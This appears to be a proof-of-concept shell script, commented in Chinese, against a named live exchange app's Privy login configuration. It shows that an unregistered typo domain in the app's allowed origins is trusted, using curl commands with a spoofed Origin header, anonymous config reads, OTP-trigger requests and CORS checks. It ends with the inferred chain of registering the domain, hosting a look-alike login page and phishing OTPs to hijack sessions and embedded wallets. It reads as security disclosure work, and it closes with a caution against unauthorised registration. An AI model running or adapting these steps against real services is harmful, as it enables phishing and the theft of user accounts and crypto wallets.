# Privy 生产应用 allowed_domains 拼写残留 → 可抢注域成为可信登录 Origin
# 目标示例：pro.edgex.exchange / appId clxcopqh4044jjoh4i0y2ux1h（公开值，从首页主 chunk 取）

APPID='clxcopqh4044jjoh4i0y2ux1h'
SUS='https://edgex-pre06edgex.exchange'      # 白名单里的拼写残留（正确形态 edgex-pre06.edgex.exchange）
MAIL='<self-controlled@inbox>'               # 必须自建可控邮箱

# ── 0) 取 appId（若未知）
# curl -sS --noproxy '*' https://pro.edgex.exchange/ | grep -oE 'clx[a-z0-9]{20,}'
# 主 chunk: grep -rEo 'privy-app-id|appId["'"'"']?\s*[:=]' dist/assets/*.js

# ── 1) 匿名读取生产应用配置，白名单全量可见
curl -sS --noproxy '*' -D - \
  -H "privy-app-id: $APPID" \
  "https://auth.privy.io/api/v1/apps/$APPID" | tee app_cfg.json
# 判据：HTTP 200；jq '.allowed_domains' 中同时出现
#   - "https://edgex-pre06edgex.exchange"   ← 拼写缺 “.” 的错误形态
#   - 且【没有】"https://edgex-pre06.edgex.exchange"

# ── 2) 证明该域可被第三方抢注（未注册 / 无历史）
dig +short edgex-pre06edgex.exchange            # 期望空 / NXDOMAIN
curl -sS -o /dev/null -w '%{http_code}\n' \
  https://rdap.identitydigital.services/rdap/domain/edgex-pre06edgex.exchange   # 期望 404
curl -sS "https://crt.sh/?q=edgex-pre06edgex.exchange&output=json"              # 期望 []

# ── 3) 主判据：Privy 按字面精确匹配信任该 Origin，并发出真实品牌 OTP
curl -sS --noproxy '*' -D - -X POST \
  "https://auth.privy.io/api/v1/passwordless/init" \
  -H "privy-app-id: $APPID" \
  -H "Origin: $SUS" \
  -H 'Content-Type: application/json' \
  --data "{\"email\":\"$MAIL\"}"
# 期望：HTTP 200 {"success":true}
#       Access-Control-Allow-Origin: https://edgex-pre06edgex.exchange
#       Access-Control-Allow-Credentials: true
#       自建邮箱收到 from no-reply@mail.privy.io / subject "Your login code for <brand>"

# ── 4) 阴性对照（缺一不可，否则只能说“白名单里有这个名字”，不能说“门禁被绕过”）
for O in https://evil.example "" https://edgex-pre06.edgex.exchange https://pro.edgex.exchange; do
  echo "== Origin: ${O:-<none>}"
  curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' -X POST \
    "https://auth.privy.io/api/v1/passwordless/init" \
    -H "privy-app-id: $APPID" ${O:+-H "Origin: $O"} \
    -H 'Content-Type: application/json' \
    --data "{\"email\":\"nobody-1589@example.com\"}"
  sleep 1
done
# 期望：evil → 403 invalid_origin / 无 Origin → 403 missing_origin
#       正确形态域 edgex-pre06.edgex.exchange → 403 invalid_origin（证明是拼写残留）
#       真实前端 pro.edgex.exchange → 200

# ── 5) 证明“过了 Origin 门禁”而非“根本无门禁”
curl -sS --noproxy '*' -D - -X POST "https://auth.privy.io/api/v1/passwordless/authenticate" \
  -H "privy-app-id: $APPID" -H "Origin: $SUS" -H 'Content-Type: application/json' \
  --data '{"email":"nobody-1589@example.com","code":"000000","mode":"login-or-sign-up"}'
# 期望：422 形如 invalid_credentials（已通过 Origin 校验，进入凭证校验）
#       换成 Origin: https://evil.example → 403 invalid_origin

curl -sS --noproxy '*' -D - "https://auth.privy.io/api/v1/users/me" \
  -H "privy-app-id: $APPID" -H "Origin: $SUS"
# 期望：401 Missing auth token（typo 域通过门禁）；evil.example → 403 invalid_origin

# ── 6) 浏览器侧跨域可读（预检）
curl -sS --noproxy '*' -D - -o /dev/null -X OPTIONS \
  "https://auth.privy.io/api/v1/passwordless/init" \
  -H "Origin: $SUS" \
  -H 'Access-Control-Request-Method: POST' \
  -H 'Access-Control-Request-Headers: content-type,privy-app-id'
# 期望：204 + ACAO: https://edgex-pre06edgex.exchange + ACAC: true
#       + Allow-Headers 含 privy-app-id

# ── 7) 精确匹配佐证（串匹配，不是后缀匹配）
# https://attacker.edgex-pre06edgex.exchange → 403        （子域不继承）
# https://edgex-pre06edgex.exchange:443        → 200       （端口显式写了反而命中）
# http://edgex-pre06edgex.exchange             → 403       （协议参与匹配）

# ── 8) SDK 实际使用的自建 API 反代走同一套信任（两条通道都要测）
curl -sS --noproxy '*' -H "privy-app-id: $APPID" \
  "https://privy.edgex.exchange/api/v1/apps/$APPID"      # 期望 200，返回同一 allowed_domains

# ── 9) 判定边界
# 成立（已实测）：白名单含该串 + 该域未注册 + init 200 且发真品牌 OTP + CORS 回显该 Origin
# 推断（需第三方实际注册域名后验证）：抢注 → 托管同品牌登录页 → 骗受害者 OTP → 换 Privy 会话/嵌钱包
# 注意：不要在未授权情况下真的注册该域，也不要用真实用户邮箱触发发码